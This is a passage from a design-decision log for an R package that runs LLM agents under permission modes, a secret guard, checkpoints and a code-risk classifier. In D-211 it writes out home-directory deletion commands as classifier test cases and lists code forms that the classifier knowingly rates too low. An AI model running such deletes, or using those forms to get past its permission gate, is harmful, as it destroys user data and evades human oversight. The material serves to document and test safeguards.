  change showed only after `y` and a write's content never. Contract-visible: 04 section 15.10 IC-77
  and the `builtin_ui` row, 03 section 6.8.3. Tests: test-console-ui.R "an edit or write approval
  shows the change before the answer (cheat-sheet review)", "an edit's ask shows its change; a
  denied edit leaves the file (cheat-sheet review)".
- Review fixes of Tasks 22-27 (2026-10-23):
  - An edit given as Pi's top-level `oldText` and `newText`, which the edit tool takes, shows its
    change too (`ui_request_change()` reads the input itself when it has no `edits`); it showed the
    call line alone. Contract-visible: 04 section 15.10 IC-77. Tests: test-console-ui.R "an edit or
    write approval shows the change before the answer (cheat-sheet review)".
  - The change shows once. The console's `?` view (`ui_permission_detail(asked = TRUE)`) leaves out
    the change rows its ask showed whole (the first 12) and shows the rest under a dim
    `(continued)`; an allowed edit whose ask showed its change (`ui_change_asked()` marks its
    record) sums its result up in one row, `edited fit.R · +1`, where the result printed the diff
    the ask had shown eight rows above. The RStudio dialog keeps the whole change. Contract-visible:
    04 section 15.10 IC-77. Tests: test-console-ui.R "the console's ? view shows only the change
    rows its ask cut (review of Tasks 22-27)", "an allowed edit whose change the ask showed sums it
    up once (review of Tasks 22-27)".
  - The `?` view's keys are padded to one width, so their words start in one column, and its
    interrupt key is the console's own in lower case (`ctrl-c`, `esc` in RStudio), as the banner and
    live row name it; it said `Ctrl-C
    abort the run` in every console. Contract-visible: 04 section 15.10 IC-77. Tests:
    test-console-ui.R "the detail view's keys read as the question's; it skips a fence shown above
    (D-243)".

## D-188 - P26 Prompts reach the person and name the asker; fan-out status; nested overlays (2026-10-16)
- Rule (IC-77; 03 sections 5.8, 6.8.3, 6.13, 6.17, 7.3; 04 sections 2 conditions, 6.1 `envir`, 7.9,
  7.11): an evaluation's `.gptr_message_write(text, stream, margin, k)` lifts only its own top
  capture sink and hands the text on (`gptr_message_write(from = k - 1L)`); `console_cat()` (every
  `console_write()`, the Markdown emit, the spinner, the rgui LF, block gaps) and the console UI
  (`permission`, `select`; `notify` through `console_notice()`) write through it, so prompts reach
  the console whatever `tee` is and never a tool result; for prompts and sub-agent lines
  `console_before_message(tools = TRUE)` also ends partial lines while a tool executes (conditions
  raised inside a tool still leave the waiting row alone).
- Who asks: the request record gains `agent = agent_label(run)` (L0: `"main"`, a name, a nested
  call's first prompt line quoted and cut to 30 characters); prompt
  `  sub-agent <agent> > r  <code>`, detail `sub-agent <agent> wants to use`,
  `     asks in every mode: <reason>` for `ask_human`, `sub-agent <agent> asks: ` (ask tool) and
  `sub-agent <agent>: ` (budget select). `perm_ask()` drops `agent` from the `permission_request`
  payload (the event keeps its own label). Status 2026-10-28 (verification round 6, R6-SS-8): the
  `ask_human` row reads `asks even in auto mode: <reason>`, since yolo runs the secret guard's
  reads without asking (D-267).
- Invalid answers: `a`/`p` not offered is explained; others
  `Not an answer: '<text>'. Type y, a, n ...`; after five (`?` is none)
  `No valid answer after 5 tries; refused.` with feedback
  `no valid answer was given at the approval prompt` (was a silent "the user declined").
- Progress (coordinator decision, replaces the plan's `console.status` service; no service or
  aaa-state change): the `agent_start`/`agent_end` hooks print
  `  sub-agent <agent> started (<model>)` (a worker's real model, not `worker/worker`) and
  `done (k/N) · <n> turns · <s> s` or `failed: <status>` for a child run whose outermost run is in
  the foreground, at verbosity 1+, not quiet (`console_child_shown()`); `subagent_schedule()` gives
  each child run `group` (`n`, `runs`) for `(k/N)`.
- `r_tool_execute()` tees only depth 0. A nested `peter()` without `envir =` (also in-run
  `gptr_parallel()` members) evaluates in `overlay_new(<caller>, <running session id>)` unless the
  caller is a function frame (D-04 default unchanged at top level); the `<r_session>` line names
  `res$envir`.
- Not as planned: long prompts are Task 2's (coordinator); `subagent_overlay()` stays, L4 may not
  call P06's `overlay_new()` (architecture 2.2, test-arch-layers); a held Markdown word continues
  after a prompt (D-186 `reset_line()`), so the line ends before the prompt and the word follows it.
  Out of scope: a child's run-level notices raised during the parent's pump are still recorded in
  the parent's tool result (eval_on_message); model code wrapping calls in
  `capture.output()`/`sink()` still captures prompts (documented).
- Contract-visible: request record `agent`; IC-77 lines; nested-call `envir` default; console
  display.
- Tests: test-console-message-stream.R (untee'd and nested controls; user sinks with tee FALSE),
  -render (prompt and pause in a tool frame; child predicate), -ui (who asks, ask_human, invalid
  answers), -repl (piped .stdin; 1 oracle), test-agent-dispatch.R, -agent-run (budget), -tool-ask,
  -tool-r (tee), -subagent-team (API fan-out end to end; fan-out, team, gptr_parallel lines),
  -gptr-gateway (overlay, loop labels), -copy-gateway (overlay row), -cli-claude (fixture
  claude-fantext), -subagent-backends, -northstar and fixtures/bench/prefix-baseline.json (fragment
  text). Evidence: progress/P26.md Task 6.

## D-189 - P26 Honest object sizes; console-sized agent exports (2026-10-16)
- Rule: one size rule, `env_snap_size()` (NA for environments, functions, external pointers, compact
  sequences and S7 objects), reused by `dsc_leaf_core()` and `risk_binding_leaf()`: overwrite notes
  say `size unknown`, protect_size skips NA, checkpoint capture counts NA as 0 bytes.
- Rule: `workspace_lines()` ranks an unsized value other than a function or environment at the
  median known size, ties by name (the plan's "by name rather than last"); functions, environments,
  promises and active bindings stay last, so helpers never hide data.
- Rule: `eval_parse()` parses under `keep.parse.data = FALSE`; worker results use the refhook pair;
  a settled idle fan-out child keeps only its values held by name (`subagent_export(clear =)`).
- Contract-visible: 04 sections 6.6 gptr_risk, 7.9 eval_r/env_snapshot/workspace_lines, 7.19
  worker_main, 9.3 r_performance; 03 sections 6.4 R4, 6.13, 7.5; `?peter`, `?gptr_agent`,
  `?gptr_risk`, vignette.
- Tests: env-snapshot, env-describe, perm-classify, eval-core, subagent-worker, subagent-team,
  prompt-text, mcp-server (guard). Evidence: progress/P26.md Task 7.

## D-190 - P26 The yolo permission mode (2026-10-16)
- Rule: `session_modes` ends in `yolo`; every mode list uses it (`pcli_params()` names it at L1).
  Only the person selects it; projects (against the default when the user's mode is invalid), nested
  calls and children only tighten. Codex runs workspace-write; its shell edits and deletes in the
  project ungated, as in auto.
- Rule: yolo = auto plus control exports and control-path writes, secret reads, no protect_size;
  `critical_guard` ignores control rows except `options(gptr.*)` (namespace patches and
  `~/.Rprofile` writes run, accepted risks); secret-to-network flows and deny/ask rules still apply.
  Any final allow grants the control tokens.
- Rule (every mode): deleting an `outside` path (`/tmp` too; only `tempdir()` is temp) is level 4; a
  delete keeps `file_delete` with the control target in `path_class` (plan denies such deletes
  instead of asking); the edit tool's Delete File is level 4 where `unlink()` of the path is, typed
  `file_delete` so a control path in the same patch cannot hide it. `<mode name="yolo">` reuses
  auto's text; a one-time notice on entry.
- Contract-visible: 03 sections 6.8.1-6.8.2, 8.3; 04 mode lists, IC-53 items 1/3/6, IC-65, IC-78; 05
  P11, P20; `?peter`, `?gptr_agent`, `?gptr_security`; configuration, interactive-console,
  execution-model vignettes.
- Tests: perm-gate, perm-classify, perm-plan, tool-namespace, session-object, console-*,
  prompt-context,
- Review fix (2026-10-17): `dispatch_nested()` gates a listed member when `call_risk()` of its
  actual input is above the approved level, so `peter$edit()` with a patch's Delete File of `.env`
  or an outside path asks in auto and yolo and stops `blocked` with nobody to answer; P22's
  `bridge_recheck()` is subsumed and deleted (it would ask twice). gptr-config, subagent-*, cli-*,
  ext-*, injection-e2e. Evidence: progress/P26.md Task 8.

## D-191 - P26 Codex stdio relay; CLI routes serve the session's tools; model references (2026-10-16)
- Rule: Codex always reaches gptr through `inst/gptr/mcp_relay.R` (base R): each line passes a fresh
  0700 mailbox (`req`/`resp` by rename) to a reactor task of the run that answers through
  `pcli_mcp()`, shared with the claude route (FIFO, D-104 refusals). No socket, token or Suggests;
  gone: the files-only fallback, `mcp.serve_ensure`, CLI tokens, the served-run mark,
  `reactor_allow_runs()` and the `-32002` busy rule. `gptr_mcp_serve()` unchanged.
- Rule: both CLI routes are served and validated against the session's frozen tool array (four
  defaults before a freeze); a live run's `tool_call` hooks run first. `adp_tools_on()` gives one
  notice per model whose tools are dropped (IC-74 unchanged). A registered provider alone is its
  first model in `model_match()` (before fuzzy), alias names normalise like ids, `/model` checks
  before the first prompt; alias `codex-cli`.
- Contract-visible: 03 sections 1.3, 2.3, 6.1, 6.14, 8.3, 8.4, 9.2, 10.4, 12.4; 04 sections 3.2,
  6.3, 7.0, 7.18, 8.2, 8.5, IC-19, IC-57, IC-58, IC-65, IC-79; 05 P18, P20; P19, P20 notes;
  `?gptr_mcp_serve`, `?gptr_options`; language-models vignette; layering edges console ->
  `model_canonical()`, mcp -> `tool_call_hook()`.
- Tests: cli-*, mcp-*, http-reactor, catalog-models, console-commands, provider-openai-completions,
  aaa-state.
- Review fix (2026-10-17): a served tool other than `r` runs through `tool_run()` (source
  attribution, result check) and, when reported, in `tool_execute_frame()`, as in the agent loop;
  contract edges mcp -> `tool_run`, `tool_execute_frame`.

## D-192 - P26 Codex progress and claude-cli tool calls while they run (2026-10-16)
- Rule: `run_on_event()` passes a provider's informational `tool_execution_start`/`_end` to the
  session's hooks (the plan's "as today" was wrong: the run dropped them); Codex marks them
  `informational = TRUE` and `ev_track()` skips them, since its steps run outside R.
  `mcp_serve_call()` reports a call served in a live run outside a tool call (both CLI routes; an
  MCP client during a run) under its gate's call id `mcp_<id>`, the end with the result's `content`,
  `details` (served r adds `objects`, `plots`, `error`) and execution time; Codex's `mcp_tool_call`
  items for gptr are skipped. Gate unchanged; IC-53's guard, grant expiry and control tokens cover
  the served calls as loop calls.
- Rule: on a CLI route (model `type = "cli"`) verbosity 2 prints each thinking block's first line
  dim, without a bold title's `**`, once its line end or the width completes it, after clearing the
  waiting row, whose clock runs on; Codex ends a reasoning item with a line end. Other routes
  unchanged. builtin:cli's `agent_start` hook probes the CLI first.
- Open: Codex token streaming needs the app-server driver (v1.x); the row after a tool line is
  Task 4's.
- Contract-visible: 03 sections 1.3, 8.3; 04 sections 8.5, 10.4; P20 note; vignette. Out of lane:
  agent-run.R, ext-events.R.
- Tests: console-render, cli-claude, cli-codex (`codex-progress.jsonl`), mcp-server. Evidence:
  progress/P26.md Task 10.
- Review fix (2026-10-17): the reporting is skipped only when the served call's own run has a tool
  on the stack (`identical(run_current(), run)`), so a nested CLI run inside its parent's tool
  reports its calls and its approved or yolo control exports run.

## D-193 - P26 Bedrock Converse with SigV4 signing (2026-10-17)
- Rule: the adapter `bedrock-converse` (`R/provider-bedrock.R`, `builtin:bedrock`) streams
  ConverseStream signed with AWS Signature Version 4 in pure R (HMAC-SHA256 on
  `cli::hash_raw_sha256()`, a CRC-32 table in R). Region (`compat$region`, required) and endpoint
  (`base_url`) are data of a registered record; there is no built-in record, so AWS and a SigV4
  gateway are both configuration, and the `bedrock` bearer record is unchanged. The record's `auth`
  is `AWS_SECRET_ACCESS_KEY`; `AWS_ACCESS_KEY_ID` and the optional `AWS_SESSION_TOKEN` come from the
  vault, else the environment (registered for redaction, origin-bound), never the credential store.
- Rule: two request-spec fields instead of a new transport (the plan named none): `stream = "raw"`
  pushes each 2xx chunk unsplit (the normaliser owns the event-stream framing; the adapter declares
  `http_sse`, the HTTP streaming driver), and `sign(method, url, body, value)`, which
  `http_handle()` calls per attempt, so the key pair is materialised only in `http-request.R` and a
  re-send is signed at its own time.
- Rule: no `toolChoice`, cache points or thinking request fields are sent
  (`forced_tool_choice = FALSE`, `cache = "none"`); reasoning in the stream is decoded and replayed
  signed to the same model only. Tool ids follow the Anthropic rule in the hand-off
  (`provider-transform.R`).
- Review fix (2026-10-18): `AWS_ACCESS_KEY_ID` is a secret name (`_ID` after `KEY` is no plain
  suffix; G6 section 3.3 and P03 listed it as plain), so `gptr_env(set_env = FALSE)` and trusted
  `.env` discovery keep it in the vault and children drop it like the secret key.
  `child_env_provider_key()` gives a `bedrock-converse` worker the key id and session token with the
  secret key. `returns =` adds the IC-71 instruction to the last user message; with no tools to
  send, past tool calls and results are text (Converse needs `toolConfig` for `toolUse` and
  `toolResult` blocks). `check_adapter()` replays binary `<case>.bin` fixtures (the body chunks of a
  `stream = "raw"` request) unsplit; `make_fixtures.R` writes two Bedrock cases with CRC-32s read
  from gzip trailers. Rotated environment credentials take effect at the next session start or a
  `gptr_env()` reload (the P05 vault-first order, documented in IC-80, not changed).
- Contract-visible: 03 sections 1.3, 2.1, 3.2, 8.1, 11.1; 04 sections 3.2, 7.12, 8.1, 10.3, IC-80;
  `?gptr_provider` (`compat` region, a SigV4 gateway record example).
- Tests: provider-bedrock (new), live-bedrock (opt-in), arch-layers (122 files), auth-secrets (the
  key id is a secret name); `setup.R` clears the key-pair variables; the scripted wire of
  `replay_helpers.R` takes raw bodies; `fixtures/sse/bedrock-converse/` (tool_use, throttled).
  Evidence: progress/P26.md Task 11.
- Amended by D-250 (thinking-1): Claude models declared adaptive get thinking in
  `additionalModelRequestFields`.

## D-200 - P26 CLI usage is the increase of the CLIs' running totals (2026-10-18)
- Rule: claude-cli's `total_cost_usd` is the CLI session's running total, also after `--resume`
  (seurat-claude: each run's first result was the previous total plus its cost); the baseline resets
  only for a child that starts a fresh CLI session, a turn costs the increase, a smaller total (a
  session not resumed) counts whole (04 section 8.5).
- Rule: Codex's `turn.completed` usage is the thread's running total, also on `exec resume` (probe:
  17106/12160/5, then 34231/29056/10); an exec on the thread of the previous `turn.completed`
  records each count's increase, one on a new thread the whole; an increase below zero or of an
  unknown count is unknown (IC-74).
- Rule: budget question and stop message print tokens with `format_count()` (`2.0M`), cost with
  `format_cost()`.
- `--max-budget-usd` unchanged, not probed live (no real CLI in this lane): in kdps-claude
  captures/32 a resumed session already at $6.20 ran a turn of several tool calls under
  `--max-budget-usd 5` unstopped, so the flag counts the process's own spend. Open: a direct live
  probe.
- Contract-visible: 04 section 8.5 (both routes); 03 sections 5.5, 8.3; the budget message text.
- Tests: cli-claude-result, cli-codex, agent-run, session-budget. Evidence: progress/P26.md Task 12.

## D-201 - P26 Calls served to a CLI route pass the checkpointers (2026-10-18)
- Rule: a reported served call (a live run with no tool of its own on the stack: both CLI routes, an
  MCP client during a run) runs between `checkpoint_before()` and `checkpoint_after()` as
  `dispatch_steps()` runs a call, so `/undo` restores its objects, files and state (#24:
  seurat-claude, kdps-claude and codex kept the undone turn's objects, every turn `objects 0/0`). A
  call served inside its run's own tool stays covered by that tool's checkpoint.
- Rule: on a CLI route the files checkpointer's `before()` does not sync: `ckpt_on_cli()` syncs at
  `agent_start`, and a sync there absorbed the edits the child made before its served call (the
  triage fix alone: files `1/1`, the child's edit not restored). Each change is recorded once, in
  the served call's fragment or in the turn scan; an aborted run has no `turn_end`, so on a CLI
  route `agent_end` scans too, after builtin:cli has stopped the child (builtin:checkpoints loads
  after builtin:cli; review: a cancelled Codex turn's own edits were absorbed by the next sync,
  files `0/0`). A scanned target is captured only while it is as the last scan saw it (its hash,
  or without one its size and mtime), so a child's edit of it does not become a pre-image (the
  turn scan records it with the turn-start content); a target no scan observed gets its state
  just before the served call (D-313).
- Contract-visible: 04 IC-79 (served calls are checkpointed; contract edges `checkpoint_before`,
  `checkpoint_after`).
- Tests: mcp-server, cli-claude, cli-codex, ckpt-files, ckpt-rewind (an aborted turn), arch-layers.
  Evidence: progress/P26.md Task 15.

## D-202 - P26 No automatic compaction on the CLI routes; plan-cli usage is no context size (2026-10-18)
- Rule: a `plan-cli` reply's usage sums the CLI's model calls of one turn (codex: 10 threshold
  compactions in 13 prompts at ~4.2k estimated tokens), so `reported_total()` is NA for it: the
  projection anchors on an earlier API reply or the estimate, also after a `/model` switch to an API
  route. It does not update the estimator multiplier either (an addition to the triage fix: clamped
  at 3, a CLI turn's ratio would triple the next API projection).
- Rule: the checkpoint compactor's threshold and cold rules never trigger for a CLI model
  (`type = "cli"`), nor the halved `r` result budget (it asks `compact.should`): the CLI compacts
  its own conversation, and a checkpoint is one more turn on it. `/compact` still runs (Task 17 is
  to start a fresh CLI conversation from its summary).
- Rule: a `session_compact` of a foreground run prints one dim line,
  `conversation compacted: <before> -> <after>
  tokens`, from the compaction entry (out of lane: console-render.R, one hook).
- Contract-visible: 03 section 6.11 (incl. its tool-output sentence), the `r` result budget row,
  section 12.5; 04 `compact_should` and `format_eval_result` rows, IC-71 compaction row; the console
  notice.
- Tests: prompt-compact, agent-run, console-render. Evidence: progress/P26.md Task 16.

## D-203 - P26 A rewind or a compaction starts a fresh CLI conversation (2026-10-18)
- Rule: builtin:cli handles `session_tree` and `session_compact`: the session's child is stopped (no
  interrupt wait) and its claude session id, Codex thread and Codex usage baseline are forgotten, so
  the next build starts a fresh CLI conversation whose first message carries the remaining path or
  the compaction checkpoint (#26: seurat-claude, after `/undo` claude-cli quoted the undone prompt
  word for word). Before, the next turn resumed the same CLI conversation, which `pcli_unseen()` can
  only extend.
- Every rewind resets, a workspace-only one too (one rule: at worst a needless fresh conversation,
  never a stale one). The claude cost baseline restarts in build() with the fresh session (D-200);
  the Codex one is cleared, so a reused thread id never turns a whole count into an increase.
- Contract-visible: 04 IC-65 (continuity bullet); 03 sections 6.11, 8.3 (both routes).
- Tests: cli-claude, cli-codex. Evidence: progress/P26.md Task 17.

## D-204 - P26 A claude-cli answer that follows a served call usually arrives whole (2026-10-18)
- Finding (#31): the hold is upstream of gptr, in what the claude CLI emits (the CLI or the model
  stream it receives). The CLI's transcript (`~/.claude/projects/<cwd>/<session>.jsonl`) stamps each
  content block when the CLI completes it. Aligned with the ts.py recordings, 13 of 16 kdps-claude
  and 11 of 12 seurat-claude answers after a served call printed half their text within 0.25 s of
  that stamp, in one burst; the others began seconds earlier and the rest streamed. A message's
  thinking and text blocks complete milliseconds apart (kdps 06:50:55.655/.666 and 07:37:00.938/.941
  UTC); answers after a user line have spread stamps and streamed live.
- gptr forwards and renders each delta as it arrives, also after a served call (fake CLI: deltas 0.4
  s apart print 0.8 s apart). Ruled out: pcli_claude_result() printing the result (seurat turn 1 had
  earlier text, so the answer came as deltas) and console_render_on() FALSE (the waiting row, which
  needs it, redrew during the hold). No gptr change.
- Open: telling the CLI apart from its model stream needs a live probe of the CLI's API stream (not
  in this lane).
- Contract-visible: 03 section 8.3 (one sentence). Tests: cli-claude. Evidence: progress/P26.md
  Task 22.

## D-205 - P26 The steering notice on a CLI route says when the steer is sent (2026-10-18)
- Rule: while the run's model has type `"cli"`, the steering notice (typed line or pause menu) ends
  `; it is sent after
  the CLI's current response` (#34: kdps-claude and seurat-claude steers arrived after the CLI's
  whole answer while the notice said `it reaches the agent at its next step`). Delivery and the
  follow-up notice are unchanged (P26 Task 3).
- The triage asked for the session's provider type; the notice reads the run's model instead, whose
  response is in flight (a router can pick a CLI model), as console-render.R's CLI thinking rule
  does. Before a run's first request it is unset, and the steer then joins that request, so the
  default wording holds.
- Contract-visible: 04 IC-76 (notices). Tests: console-typing. Evidence: progress/P26.md Task 25.

## D-206 - P26 Run lines, /cost and /context describe the run, its sub-agents and the CLI (2026-10-18)
- Rule: the status line counts the run's own requests (`agent_end`'s `usage` rows) instead of the
  session's turns, which the payload keeps (kdps-claude: `1 turn`, `2 turns`, ... `12 turns` over
  one-turn runs), and adds `sub-agents <cost>` from the rows other sessions charged to the session
  during the run (IC-66: a fan-out child's rows reach the root through its container;
  `done · 2 turns · 156.7k tokens · $0.2125` left out $0.85).
- Rule: `format_cost()` of request costs is the known sum plus a count of the requests of unknown
  cost (`$9.5100 + 1
  request of unknown cost`), `unknown cost` when none is known, wherever a cost prints (the status
  line, the `print()` and `gptr_usage()` footers, `/cost`): one aborted claude-cli request hid the
  session's known $9.51. `NA` values in the data are unchanged (IC-74).
- Rule: `/cost` prints `<agent>  <n> requests, <tokens> tokens in, <cost>` per agent name and one
  `Total:` line (it printed a data frame by session id, cut at 20 rows, and two totals). `/context`
  on a request whose usage row has route `plan-cli` adds
  `The CLI keeps its own transcript; its last turn reported <n> input tokens over all its
  model calls.` (that row's input and cache tokens: a sum over the turn, no context size, D-202).
- The triage's `+ $0.85 sub-agents` is its own part, `sub-agents $0.8500`: joined to an own cost
  with unknown requests it read `$0.0010 + 1 request of unknown cost + $0.5000 ... sub-agents`.
- Contract-visible: 04 IC-77 item 6; 03 section 6.17 (status line, `/cost`, `/context`);
  `?gptr_usage` (footer).
- Tests: console-render, console-commands, session-budget, session-object, console-jupyter-progress,
  console-fences. Evidence: progress/P26.md Task 29.

## D-207 - P26 Cut fences say so inside the fence; Codex commands without their shell; cut thinking lines (2026-10-18)
- Rule (#40; amends D-187 and P26 Task 5's cap lines): a tool-call fence cut at 20 lines (dim) and
  the `?` detail's plain one cut at 40 end with a `# … +N more lines` line before the closing fence
  (it followed the fence as `(+N more lines)`, so a copied block looked whole: seurat-versa, codex).
  The one-line prompt keeps `(+N more lines)` (IC-53 item 8).
- Rule (amends D-192): a Codex `command_execution` event's `input$command` drops the `<shell> -lc`
  wrapper of a single-quoted script without a single quote of its own, or a bare word
  (`/bin/zsh -lc 'wc -l x.csv'` -> `wc -l x.csv`); other commands, such as a double-quoted script,
  stay whole. `console_preview()` shows an input's one-line `command` after its `code`, so the call
  reads `● codex_shell  wc -l x.csv`; a command of several lines keeps the one-line JSON preview, so
  no line is hidden.
- Rule (amends D-192): a CLI route's thinking line is cut once it passes the width, with cli's
  ellipsis (it was cut on reaching the width with none, so the rest of a line exactly that long was
  dropped unmarked).
- Contract-visible: 04 section 8.5; 03 sections 6.17, 8.3. Tests: cli-codex, console-fences,
  console-ui, console-render. Evidence: progress/P26.md Task 31.

## D-208 - P26 A CLI route's whole blocks end their line; text blocks in a row are separated (2026-10-18)
- Rule (#41; amends D-192): `pcli_text_block()` streams a whole block as one delta ending with a
  line end, so the console shows a Codex message's last word when the item completes (it was held
  until the next event, 1.5-9.5 s live). The kept block is unchanged: the triage's
  `paste0(text, "\n")` on the block would have added a line end to the answer (`$text`,
  `msg_text()`). A Codex reasoning item's thinking block no longer keeps its own line end.
- Rule (amends D-186): on the console, a text block that directly follows another text block of the
  run opens its own block, one blank line between them (three Codex messages printed on adjacent
  lines). All routes.
- Contract-visible: 03 sections 6.17, 8.3; 04 section 8.5. Out of lane: console-render.R. Tests:
  cli-codex (`codex-messages.jsonl`). Evidence: progress/P26.md Task 32.

## D-209 - P26 Plots of calls served during a run reach the person's device (2026-10-18)
- Rule (#42): `mcp_serve_r()` evaluates with `plots = "auto"` while the session has a live run, as
  the loop's `r` tool does: on the person's open device, or on a new one when a human is present
  (kdps-claude: the console showed `[1 plot]`, `dev.list()` was NULL). Without a run
  (`gptr_mcp_serve()` between runs) it keeps `"capture"`, offscreen. The model still gets the image
  either way.
- Contract-visible: 04 IC-79 (served calls bullet). Tests: mcp-server. Evidence: progress/P26.md
  Task 33.

## D-210 - P26 sub-agents from model code keep the session's model; the egress question names them (2026-10-18)
- Rule: a `peter()`, team or fan-out started inside a run without `model =` runs on the running
  session's model, before the `model` setting and `model_default()` (P19 note 8 and the container
  order superseded); a team member takes the agent's model, else the call's, else the team's.
- Rule: a child session resolves its model as the running session (or its team or fan-out) sees it
  and registers that session's own spec of the model's provider or router at rank 0
  (`registry_model_spec()`, also used by `gptr_parallel()`'s team), so a session started with
  `model = <spec>` passes it on.
- Rule: `egress_check(asker =)`; inside a run (`run_current()` non-NULL), when `gateway_guards()` or
  `subagent_guards()` pass the model as `asker`, the question starts "The agent's code starts a
  sub-agent on <ref>, which sends its prompt to <id>"; System 1 passes none.
- Contract-visible: 03 section 6.13; 04 sections 6.1 `model` row, 7.2 `registry_model_spec()`, 7.8
  `gateway_run()` and `egress_check()` rows, IC-39; `?peter`.
- Tests: gptr-gateway (model code without `model =`; on a provider or router spec), subagent-team
  (team and fan-out on a provider spec), gptr-config (egress question inside a run).
  Evidence: progress/P26.md Task 13.

## D-211 - P26 a path held in a name assigned from literals is that path (2026-10-18)
- Rule: `risk_scan()` keeps, for each name assigned outside a function body, the values it may hold,
  folded by `risk_fold()` (which also resolves such names), NA for one the code computes (an
  assignment that does not fold, a replacement call, a `for` variable, `assign()`). A straight-line
  assignment replaces them (the `r` tool stops at the first error) unless the code assigns the name
  with `<<-` (a function may do so later); one in a branch, loop or call adds its value, and the
  binding before the code when it comes first; a loop that assigns the name, by a replacement call
  too, makes it computed. Outside function bodies the path arguments of risk rows,
  `file(open = "w")` and the `peter$` file members fold with it and report the path of the worst
  class, so `p = '~'; unlink(p, recursive = TRUE)` is 4 (D-132's "4 only for a direct literal
  target" amended for paths; a command, SQL or Python held in a name stays 3).
- Rule: `normalizePath()` and `path.expand()` fold their `path` argument only (`mustWork = FALSE` no
  longer hides it).
- Rule: a rebinding the walk does not see keeps the earlier value and can lower a level (accepted:
  the classifier is advisory): `p = tempfile(); with(list(p = '~'), unlink(p, recursive = TRUE))` is
  1 (was 3); likewise `within()`, `bquote(.())`, `assign()` in a loop, a function or with a computed
  name, `list2env()`, `load()`, `rm()`, `delayedAssign()`, `makeActiveBinding()`, a replacement
  through an environment alias (`e = environment();
  e$p = ...`), `replicate()` and a function from an earlier turn. A name's new value is stored after
  its right side is walked, so `p = tempfile(fileext = file.remove(p))` checks the earlier `p`, and
  `assign()` takes the name its `x` argument matches (review: both lowered a level).
- Contract-visible: `gptr_risk()` levels, `path` and `path_class` of such calls (03 section 6.8.1);
  checkpoint `files` targets.
- Tests: perm-classify (a name assigned outside a function body; a straight-line reassignment; a
  value that uses the name; computed, branch-default, loop, `<<-` and named `assign()` forms stay
  3), perm-gate (auto asks a person). Evidence: progress/P26.md Task 14.
- Amended by D-293 (F-9): a `for` variable takes the folded values of its sequence, and
  `list.files()` and `dir()` with full names and `fs::dir_ls()` of a literal folder name a file in
  it, so neither is a name the code computes.

## D-212 - P26 a fan-out child gets its element alone as `.x`; context "none" is refused (2026-10-18)
- Rule: for every backend a fan-out child's element is bound alone in its overlay as
  `.x = list(<key> = <element>)` and attached as `.x[["<key>"]]` (P19 Task 5's in-place
  `cohorts[["A"]]` label and whole-list `.x` superseded; `subagent_element_label()` removed). The
  list is a binding of the child's private values environment (`spec$bind` now names such bindings),
  and `subagent_unbind()` removes and defuses it when the child settles (rule R6), so after an
  inline or cli fan-out the caller's next edit stays in place. A worker's parent keeps its values
  environment and shipped objects, so that edit still copies the element once (as before; Open in
  P26.md).
- Rule: `parallel =` with `.opts$context = "none"` (which dropped every child's element without a
  warning) is `gptr_error_invalid_argument` naming `.opts = list(context = "names")`, before replay
  or any child starts.
- Deviation from the triage design: its `bind = list(.x = ...)` made `test-copy-subagent.R` copy
  `cohorts$A` once (a list freed by the collector keeps its elements referenced), hence the values
  binding and the defuse.
- Contract-visible: 04 sections 6.1 `parallel` row, 6.5 `gptr_map()` (IC-36); 03 sections 4.1.6 and
  10.4 item 5; `?peter`.
- Tests: subagent-team (a symbol and a call input bound alone; context "none" refused with no
  request), copy-subagent (a child returning `length(.x[[1]])` leaves `cohorts$A` editable in
  place). Evidence: progress/P26.md Task 18.

## D-213 - P26 a plain assignment overwrites a binding of the evaluation environment only (2026-10-18)
- Rule: `gptr_risk(envir =)` reports "overwrites `x`" (level 2, 3 above `gptr.protect_size`) for a
  plain `=`/`<-` or a `for` variable evaluated in `envir` only when `x` is bound in `envir` itself,
  where R creates the binding; `<<-`, `assign()`, replacement calls (an environment changes by
  reference) and an assignment inside a call that may evaluate it elsewhere (`local(envir =)`,
  `with()`, `within()`, `evalq()` and the other unknown-effect calls of IC-31; amended by D-346 for
  one-argument `local()`) still look up the enclosing
  environments to the global one. A sub-agent overlay's `x = ...` over a caller's `x` is level 1
  (new object), as is one in plan mode's scratch overlay over the home (it runs there and is
  discarded).
- Contract-visible: `gptr_risk()` levels and `sizes` for code in a child environment (04
  `gptr_risk()`, `?gptr_risk`).
- Tests: perm-classify (an overlay's plain assignment; `<<-`, `assign()`, `with()`, `local()`, a
  replacement and a binding of `envir` itself still flag), subagent-team (a manual-mode fan-out asks
  nothing and its children's calls run). Evidence: progress/P26.md Task 23.

## D-214 - P26 a rewind reports each item once, by its outcome after the whole rewind (2026-10-18)
- Rule: `gptr_rewind()`'s plan (`preview = TRUE`, the `session_before_tree` payload) keeps one row
  per item and its report (`s$last_rewind$report`, the `gptr.rewind` entry, `session_tree`) one line
  per plan item: its last row or line in application order (for an undo, its oldest record), after
  the chain rule that credits a conflict following an earlier success. `/undo` therefore asks only
  about items whose final outcome is not restored; an object a turn creates and later changes (an
  environment modified in place) is removed without a question.
- Rule: a report line belongs to the longest plan item it starts with (`<item>: `, lengths in bytes,
  so a name not valid UTF-8 never stops a rewind partway); a line of no plan item (a checkpointer
  without `preview()`, such as artifacts or a plugin) is its own key, so a not-restored line is
  never dropped for another item (`k: a` and `k: b` stay apart).
- Rule: known limits: a reference object the turn reaches through a new binding (`e = g`, then
  `e$v = 1` in a later call) keeps its in-place change while the report shows only the binding
  removed (silent in one call already); when a newer record fails and the older one then conflicts,
  the item reads as a conflict, not the newer record's reason (it still counts as not restored).
- Contract-visible: 04 section 6.5 `gptr_rewind()`; `?gptr_rewind`.
- Tests: ckpt-rewind (a turn creating `e` and `a.txt` in one call and changing both in a later call:
  a preview of two rows, `/undo` asks nothing, the report is `file a.txt: removed` and
  `object e: removed (created by the
  turn)`; objects `k: a` and `k: b`, one changed after the turn: two lines and the partial warning;
  an object whose name is not valid UTF-8: rewound in full). Evidence: progress/P26.md Task 28.

## D-215 - P26 /env and /checkpoints wording: counts, patchworks, sessions, local times (2026-10-18)
- Rule: `gptr_describe()` counts agree with their noun ("1 layer", "1 binding", "1 unevaluated
  promise"); a `patchwork` (through the `ggplot` method) is `<patchwork> of <n> plots`: its own plot
  unless that is patchwork's empty filler, and each of its `patches$plots` (in `meta` under S7
  ggplot2), a nested patchwork counting its plots.
- Rule: new method `gptr_describe.gptr_session()`:
  `<gptr_session> <kind>, model <ref>, <status>, <n> turn(s),
  <cost>`; level 2 adds `children: <names>`. /env, `<attached>` and `peter$describe()` no longer
  list its `.d`.
